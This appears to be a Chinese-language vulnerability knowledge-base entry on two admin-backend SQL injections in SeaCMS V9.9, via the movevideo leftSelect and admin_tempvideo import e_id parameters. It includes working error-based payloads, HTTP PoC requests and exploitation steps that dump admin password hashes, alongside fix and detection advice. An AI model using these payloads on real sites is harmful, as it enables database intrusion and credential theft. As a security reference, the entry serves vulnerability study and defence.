---
id: web-generic-sqli-seacms-v99-admin-unquoted-concat-leftselect-eid
title: SeaCMS V9.9 后台两处 addslashes 失效的无引号拼接 SQL 注入：movevideo 的 leftSelect 与 admin_tempvideo import 的 e_id 报错注入
type: scenario
domain: web
path: web/generic/sqli
technique: seacms-v99-admin-unquoted-concat-leftselect-eid-sqli
tags:
- php
- seacms
- cms
- sqli
- error-based
- updatexml
- extractvalue
- backend
- addslashes-bypass
cve: []
severity: high
confidence: medium
status: verified
affected_versions: SeaCMS V9.9（原文称某cms V9.9）
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1287
  verified_at: '2026-12-15T05:17:46+08:00'
  notes: 已对照原文及 25 张图核对：movevideo 分支第 143 行 update sea_data set tid= $rightSelect where tid=$leftSelect 无引号拼接（图09）、admin_tempvideo action=import 的 $ids=implode(',',$e_id) 拼 IN(...)（图10/11）、伪全局变量+addslashes 背景（图01-08）均与原文一致；两处 payload 与最终 SQL 照原文整理，原文未给注入成功回显截图，confidence medium 合理；affected_versions 初稿 SeaCMS V9.9 与原文一致未改动；dedup 候选（admin_members/datarelate/dmku/comment-rlist）入口参数均不同，非同一利用链；无来源字段，路径合法。未验证点：PoC 未复跑。
url: /docs/web/generic/sqli/web-generic-sqli-seacms-v99-admin-unquoted-concat-leftselect-eid/
draft: false
kb_aliases:
- SeaCMS movevideo SQL注入
- SeaCMS leftSelect SQL注入
- SeaCMS e_id SQL注入
- admin_tempvideo.php import 注入
- 海洋CMS 后台 SQL 注入
- addslashes 无引号拼接注入
- updatexml extractvalue sea_admin
---

## 一句话结论

SeaCMS V9.9 在 `filter.inc.php` 与 `common.php` 里对 `_GET/_POST/_COOKIE` 的所有键值做伪全局变量赋值并 `addslashes`，但后台两处 SQL 拼接都没有用单引号包裹参数，导致 `addslashes` 完全失效：`action=="movevideo"` 分支（第 143 行）把 GET 传入的 `$leftSelect` 直接拼进 `update sea_data set tid= $rightSelect where tid=".$leftSelect`；`admin_tempvideo.php?action=import` 把数组 `$e_id` 经 `implode(',',$e_id)` 拼进 `SELECT ... FROM sea_temp WHERE v_id IN (".$ids.")`。后台会话下用 `updatexml`/`extractvalue` 报错注入即可读库，包括 `sea_admin` 的 `name,password`。

## 原理

- **伪全局变量与 addslashes**：`include/filter.inc.php` 对 `_GET/_POST/_COOKIE` 逐键 `_FilterAll` 并 `${$k} = ...`，随后 `include/common.php` 又用 `_RunMagicQuotes` 再赋一次（同样是 `addslashes`）；所有请求参数因此自动成为同名全局变量，值被 `addslashes` 转义 `' " \`。
- **注入点 1（movevideo）**：`elseif($action=="movevideo")` 先 `if(empty($leftSelect) || empty($rightSelect)) { ShowMsg("请选择分类","-1"); exit(); }`，然后 `$dsql->ExecuteNoneQuery("update sea_data set tid= $rightSelect where tid=".$leftSelect);`。`$leftSelect` 前面没有引号，属于数字上下文，`addslashes` 只加反斜杠，对空格、`)`、`or`、函数名毫无作用 → 数字型注入。
  - 原文 payload 与最终 SQL：`&leftSelect=1 or updatexml(1,concat(0x7,user(),0x7e),1)` → `UPDATE sea_data SET tid= 1 where tid= 1 or updatexml(1,concat(0x7,user(),0x7e),1)`（原文只给 leftSelect 片段，最终 SQL 里 rightSelect=1，说明两者都要非空才能通过 empty 校验）。
- **注入点 2（admin_tempvideo import）**：`require_once(dirname(__FILE__)."/config.php"); CheckPurview();` 需后台会话；`if($action=="import")` 分支：`$ids = implode(',',$e_id); $tid=$type; $sql="SELECT v_id,...,v_director FROM sea_temp WHERE v_id IN (".$ids.")"; $dsql->SetQuery($sql); $dsql->Execute('import_list');`。`e_id` 是数组（`e_id[0]=...`），元素经过全局 addslashes 后 `implode` 成串，`1) or extractvalue(...)-- ` 用 `)` 闭合 `IN()`、`or` 追加条件、`-- ` 注释掉剩下的 `)`；引号并未出现在 payload 里，addslashes 无从转义。
- **报错函数读数据**：MySQL 5.1+ 的 `updatexml`/`extractvalue` 在 XPath 语法错误时把参数内容带进报错回显；`concat(0x7e, (SELECT CONCAT_WS(0x23,name,password) FROM sea_admin limit 0,1))` 即可一次 dump 管理员账号与密码（0x23 为 `#`、0x7e 为 `~` 分隔）。
- **为什么成立**：防御只做了 `addslashes`（且第一层过滤被第二层覆盖，等于白写），而 SQL 拼接处参数没有引号上下文——`addslashes` 只能防“打破引号”，防不了数字/表达式拼接。

## 触发条件

- SeaCMS V9.9（原文审计版本；原文称某cms V9.9）。
- 具备后台管理员会话（两处都在后台目录，`admin_tempvideo.php` 明确有 `CheckPurview()`）。
- MySQL 回显 SQL 报错且 `updatexml`/`extractvalue` 可用（MySQL 5.1+，页面未屏蔽报错）。
- 注入点 1 需 `leftSelect` 与 `rightSelect` 同时非空；注入点 2 需 `action=import`、非空 `e_id` 数组与非空 `type`。

## 利用步骤

1. 登录后台，确认可访问后台视频管理与临时视频导入页面。
2. 注入点 1：向 `action=movevideo` 提交 `rightSelect=1` 与 `leftSelect=1 or updatexml(1,concat(0x7,user(),0x7e),1)`，观察回显 SQL 错误带出 `user()`；替换 `concat` 内子查询枚举库/表。
3. 注入点 2：请求 `admin_tempvideo.php?action=import`，提交 `e_id[0]=1) or extractvalue(1,concat(0x7e,(SELECT CONCAT_WS(0x23,name,password) FROM sea_admin limit 0,1)))-- ` 与 `type=1`。
4. 从报错回显拿到 `sea_admin` 的 `name#password`（哈希），进一步爆破或复用。
5. 原文未给出后续利用与清理步骤。

## PoC

```http
GET /seacms/admin/<后台文件>.php?action=movevideo&rightSelect=1&leftSelect=1%20or%20updatexml(1,concat(0x7,user(),0x7e),1) HTTP/1.1
Host: target
Cookie: <后台管理员会话>
```

最终执行的 SQL（原文给出）：

```sql
UPDATE `sea_data` SET `tid`= 1 where tid= 1 or updatexml(1,concat(0x7,user(),0x7e),1)
```

```http
GET /seacms/<后台目录>/admin_tempvideo.php?action=import&e_id[0]=1)%20or%20extractvalue(1,concat(0x7e,(SELECT%20CONCAT_WS(0x23,name,%20password)%20FROM%20sea_admin%20limit%200,1)))--%20&type=1 HTTP/1.1
Host: target
Cookie: <后台管理员会话>
```

说明：movevideo 所在文件原文未点明（仅给 `elseif($action=="movevideo")` 与第 143 行代码截图），`<后台文件>` 为占位；原文未给注入成功的结果截图，payload 与最终 SQL 均照原文整理。

## 变体与关联

- 同 CMS 其它 SQL 注入：[[web-generic-sqli-seacms-admin-members-multi-param]]（12.9+/13.3 后台多参数）、[[web-generic-sqli-seacms-dmku-unauth-danmaku-edit]]（12.9 前台未授权）、[[web-generic-sqli-seacms-admin-datarelate-execute-none-query]]（12.9 任意 SQL 执行）。
- 同根因（`addslashes` 遇无引号/数字拼接失效）：[[web-generic-sqli-bluecms-adjs-ad-id-union-injection]]、[[web-generic-sqli-kkcms-numeric-cid-id-del-injection]]、[[web-generic-sqli-xhcms-multi-point-updatexml-error-injection]]。
- 入口机制关联：[[web-php-seacms-variable-override-session-admin-hashstr-getshell]]（SeaCMS 9.92 变量覆盖/伪全局变量 → 后台越权），本篇的伪全局变量注册正是同一套 `filter.inc.php`/`common.php` 逻辑。
- 同篇其余漏洞：[[web-php-rce-seacms-admin-config-edit-key-name-config-write]]（admin_config 键名注入写配置文件 RCE）、[[web-php-rce-seacms-comment-page-negative-limit-error-trace-url-breakout]]（comment/api 负数 page 报错日志注释闭合 RCE）。

## 检测与防御

- 修复：`$leftSelect`/`$rightSelect` 强制 `intval` 或参数化；`e_id` 数组元素逐个整型化后再 `implode`；全站 SQL 使用预处理（`mysqli::prepare`）；统一收敛伪全局变量注册。
- 检测：后台请求参数出现 `updatexml`/`extractvalue`/`concat(`/` or `、`e_id[` 数组；SQL 报错页面或 1064 错误回显；审计日志与慢查询中异常 UPDATE/SELECT。
- 防御：生产关闭 `display_errors`、不向页面回显 SQL 错误；后台限 IP/强口令；升级 SeaCMS 修复版本；WAF 只作补充。
